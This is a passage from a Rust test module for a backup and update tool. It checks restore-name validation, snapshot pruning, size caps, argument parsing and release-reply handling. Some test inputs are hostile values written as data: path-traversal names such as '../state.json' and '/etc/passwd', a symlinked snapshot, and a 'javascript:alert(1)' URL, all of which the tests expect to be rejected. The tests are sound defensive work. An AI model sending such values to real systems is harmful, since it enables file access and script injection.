            ("state-2024-01-07.json", "{}"),
        ] {
            std::fs::write(bdir.join(name), text).unwrap();
            let err = restore_backup_in(&dir, name, None).unwrap_err();
            assert_eq!(err.0, 400, "{name}: {}", err.1);
        }
        for bad in ["", "state.json", "state.json.bak", "../state.json",
            "../state-2024-01-01.json", "state-2026-1-1.json", "state-2026-13-01.json",
            "state-2026-02-30.json", "state-2026-01-01T25-00-00-000Z.json",
            "state-2026-01-01.json/../x", "/etc/passwd", "state-2026-01-01.json.tmp-1"] {
            let err = restore_backup_in(&dir, bad, None).unwrap_err();
            assert_eq!(err.0, 400, "{bad:?}");
        }
        assert_eq!(restore_backup_in(&dir, "state-2023-03-04.json", None).unwrap_err().0, 404);
        #[cfg(unix)]
        {
            let target = dir.join("target.json");
            std::fs::write(&target, r#"{"repos":[],"source":"ok"}"#).unwrap();
            std::os::unix::fs::symlink(&target, bdir.join("state-2024-02-02.json")).unwrap();
            let err = restore_backup_in(&dir, "state-2024-02-02.json", None).unwrap_err();
            assert_eq!(err.0, 400);
            let listing = list_backups_in(&dir);
            assert!(listing["backups"].as_array().unwrap().is_empty());
        }
        assert!(restore_backup("not json").is_err());
        assert!(!dir.join("state.json").exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_point_listing_and_pruning() {
        assert_eq!(MAX_BACKUPS, 14);
        assert_eq!(MAX_BACKUP_BYTES, 64 * 1024 * 1024);
        let dir = temp_dir("restore-prune");
        let bdir = dir.join("backups");
        std::fs::create_dir_all(&bdir).unwrap();
        for day in 1..=16u32 {
            let name = format!("state-2024-01-{day:02}.json");
            let repos: Vec<Value> = (0..day).map(|i| json!({"id": i, "full_name": format!("a/r{i}")})).collect();
            std::fs::write(bdir.join(&name), json!({"repos": repos, "source": day.to_string()}).to_string()).unwrap();
        }
        std::fs::write(bdir.join("state-2023-01-01.json"), "not json").unwrap();
        std::fs::write(bdir.join("notes.txt"), "keep me").unwrap();
        std::fs::create_dir_all(bdir.join("state-2023-01-02.json")).unwrap();
        prune_backups(&bdir);
        let remaining = backup_files(&bdir);
        assert_eq!(remaining.len(), 14);
        assert_eq!(remaining.first().unwrap().name, "state-2024-01-16.json");
        assert_eq!(remaining.last().unwrap().name, "state-2024-01-03.json");
        assert!(!bdir.join("state-2024-01-01.json").exists());
        assert!(!bdir.join("state-2024-01-02.json").exists());
        // Unknown names and directories are not treated as snapshots.
        assert!(bdir.join("notes.txt").is_file());
        assert!(bdir.join("state-2023-01-02.json").is_dir());
        let listing = list_backups_in(&dir);
        let items = listing["backups"].as_array().unwrap();
        assert_eq!(items.len(), 14);
        assert_eq!(items[0]["name"], "state-2024-01-16.json");
        assert_eq!(items[0]["projects"], 16);
        assert_eq!(items[13]["projects"], 3);
        assert!(items.iter().all(|i| i["name"] != "state-2023-01-01.json"));
        // Size cap: keep newest files that fit under the byte limit.
        let dir2 = temp_dir("restore-cap");
        let bdir2 = dir2.join("backups");
        std::fs::create_dir_all(&bdir2).unwrap();
        for day in 1..=4u32 {
            std::fs::write(bdir2.join(format!("state-2024-03-{day:02}.json")), "0123456789").unwrap();
        }
        prune_backups_in(&bdir2, 14, 20);
        let names: Vec<String> = backup_files(&bdir2).into_iter().map(|f| f.name).collect();
        assert_eq!(names, vec!["state-2024-03-04.json", "state-2024-03-03.json"]);
        let _ = std::fs::remove_dir_all(&dir);
        let _ = std::fs::remove_dir_all(&dir2);
    }

    #[test]
    fn restore_point_snapshot_size_cap() {
        let dir = temp_dir("restore-size");
        let bdir = dir.join("backups");
        std::fs::create_dir_all(&bdir).unwrap();
        let err = write_snapshot_text(&bdir, "state-2024-01-01.json", "0123456789", 5).unwrap_err();
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(!bdir.join("state-2024-01-01.json").exists());
        write_snapshot_text(&bdir, "state-2024-01-01.json", "01234", 5).unwrap();
        assert_eq!(std::fs::read_to_string(bdir.join("state-2024-01-01.json")).unwrap(), "01234");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn restore_point_cli_parsing() {
        let args = |v: &[&str]| v.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(parse_main_args(&args(&["backups"]), None).unwrap(), MainAction::Run(Command::Backups));
        assert_eq!(parse_main_args(&args(&["restore", "latest"]), None).unwrap(),
                   MainAction::Run(Command::Restore { name: "latest".into() }));
        assert_eq!(parse_main_args(&args(&["restore", "state-2024-02-29.json"]), Some("notaport")).unwrap(),
                   MainAction::Run(Command::Restore { name: "state-2024-02-29.json".into() }));
        assert_eq!(parse_main_args(&args(&["restore", "state-2024-02-29T12-34-56-789Z.json"]), None).unwrap(),
                   MainAction::Run(Command::Restore { name: "state-2024-02-29T12-34-56-789Z.json".into() }));
        for bad in [&["backups", "extra"][..], &["restore"][..], &["restore", "a", "b"][..],
                    &["restore", "--bogus"][..], &["restore", "-x"][..]] {
            assert!(parse_main_args(&args(bad), None).is_err(), "{bad:?}");
        }
        assert_eq!(human_size(512), "512 B");
        assert_eq!(human_size(1536), "1.5 KB");
        assert_eq!(human_size(2 * 1024 * 1024), "2.0 MB");
    }

    #[test]
    fn update_version_comparison() {
        assert!(is_newer_version("2.22.0", "2.21.0"));
        assert!(is_newer_version("v2.22.0", "2.21.0"));
        assert!(is_newer_version("3.0.0", "2.21.0"));
        assert!(is_newer_version("2.21.1", "2.21"));
        assert!(is_newer_version("2.22.0-rc.1", "2.21.0"));
        assert!(is_newer_version("2.22.0", "2.22.0-rc.1"));
        assert!(!is_newer_version("2.21.0", "2.21.0"));
        assert!(!is_newer_version("v2.21.0", "2.21.0"));
        assert!(!is_newer_version("2.20.9", "2.21.0"));
        assert!(!is_newer_version("2.22.0-rc.1", "2.22.0"));
        assert!(!is_newer_version("", "2.21.0"));
        assert!(!is_newer_version("latest", "2.21.0"));
        assert!(!is_newer_version("2.99", "not-a-version"));
    }

    #[test]
    fn update_reply_shape() {
        let releases = "https://github.com/Rxngo/starbox/releases";
        let rel = json!({
            "tag_name": "v2.22.0",
            "name": "StarBox 2.22.0",
            "html_url": "https://github.com/Rxngo/starbox/releases/tag/v2.22.0",
            "published_at": "2026-12-26T10:00:00Z",
            "body": "  Release notes  "
        });
        let out = update_release_reply("2.21.0", releases, &rel);
        assert_eq!(out["current"], "2.21.0");
        assert_eq!(out["latest"], "2.22.0");
        assert_eq!(out["url"], "https://github.com/Rxngo/starbox/releases/tag/v2.22.0");
        assert_eq!(out["notes"], "Release notes");
        assert_eq!(out["update_available"], true);
        assert_eq!(out["error"], "");
        assert_eq!(out.get("name"), None);
        // Same version: no update, notes capped, non-GitHub URLs rejected.
        let big = "x".repeat(UPDATE_NOTES_MAX + 50);
        let same = json!({
            "tag_name": "2.21.0", "html_url": "javascript:alert(1)", "body": big
        });
        let out2 = update_release_reply("2.21.0", releases, &same);
        assert_eq!(out2["latest"], "2.21.0");
        assert_eq!(out2["update_available"], false);
        assert_eq!(out2["url"], releases);
        assert_eq!(out2["notes"].as_str().unwrap().chars().count(), UPDATE_NOTES_MAX);
        // A release without a tag is an error, not an update.
        let out3 = update_release_reply("2.21.0", releases, &json!({}));
        assert_eq!(out3["update_available"], false);
        assert!(out3["error"].as_str().unwrap().contains("tag"));
    }
}
